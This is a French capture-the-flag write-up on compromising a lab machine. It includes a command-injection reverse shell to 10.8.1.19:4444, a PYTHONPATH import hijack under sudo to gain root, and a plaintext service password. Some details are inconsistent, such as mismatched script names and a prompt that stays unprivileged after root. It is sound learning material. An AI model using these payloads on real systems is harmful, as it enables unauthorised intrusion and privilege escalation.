# <Batman's secrets>
Demblée j'ai effectué un scan de la machine via nmap sur l'intégralité des ports de la machine.
```bash
nmap <addr> -p- --min-rate 1000 -T4
Nmap scan report for 10.10.0.15
Host is up (0.021s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
21/ftp   open vsftpd
3000/tcp open 
```
On observe qu'il y a 3 ports ouverts dont un fort ftp et un port tcp, j'ai donc décidé d'appronfondir le scan sur ces 2 ports
```bash
nmap -p 3000,21 -sC -sV
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.8.1.19
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
|_drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs [NSE: writeable]
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
3000/tcp open  ppp?
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest, GenericLines, GetRequest, HTTPOptions, Help, RTSPRequest, X11Probe: 
|     Gotham Hotline: Identify yourself.
|     Unauthorized signal. Transmission terminated.
|   Kerberos, NCP, NULL, RPCCheck, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServerCookie: 
|_    Gotham Hotline: Identify yourself.
1 service unrecognized despite returning data.
```
Ensuite je décide de me connecté au serveur ftp et je constate qu'il y a un dossier log et un fichier alert.py je décide donc d'importer le fichier python.
```bash
ftp <addr>
$> get alert.py
```
je constate que c'est un script serveur j'en deduis que c'est le serveur ouvert sur le port 3000 avec le mot de passe en clair et une possibilité je décide de me connecté via nc pour maintenir la connexion entre le serveur et ma machine pour éffectuer un reverse shell
```bash
nc <addr> <port>
🦇  Gotham Hotline: Identify yourself.
$> G0th4mN33dsTh3B4t!
Authorized signal. What is the emergency?
$> ';bash -c "bash -i >& /dev/tcp/10.8.1.19/4444 0>&1" #
```
```bash
bruce@gotham:~$ id
uid=1000(bruce) gid=1000(bruce) groups=1000(bruce)
```
en etant sur la machine je cherche via linpeas.sh  une possibilité d'escalade de privilège je constate que via via bruce je peux executer un script python entant que root qui garde son PYTHONPATH dans son environnement malgré le sudo
```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh 
chmod +x linpeas.sh && ./linpeas.sh > linpeas.txt
```
```bash
bruce@gotham:~$  sudo -l
Matching Defaults entries for bruce on gotham:
    mail_badpass, env_keep+=PYTHONPATH, use_pty

User bruce may run the following commands on gotham:
    (root) NOPASSWD: /usr/bin/python3 /opt/scanner/gotham_scanne.py
```
on peut donc injecter du code via les importation
```bash
bruce@gotham:~$ echo "import os;os.system('/bin/bash')" > re.py
bruce@gotham:~$ sudo PYTHONPATH=. /usr/bin/python3 /opt/scanner/gotham_scanner.py
bruce@gotham:~$ id
uid=0(root) gid=0(root) groups=0(root)
bruce@gotham:~$ cd
bruce@gotham:~$ ls 
root.txt
scripts
bruce@gotham:~$ cat root.txt
EPI{`flag`}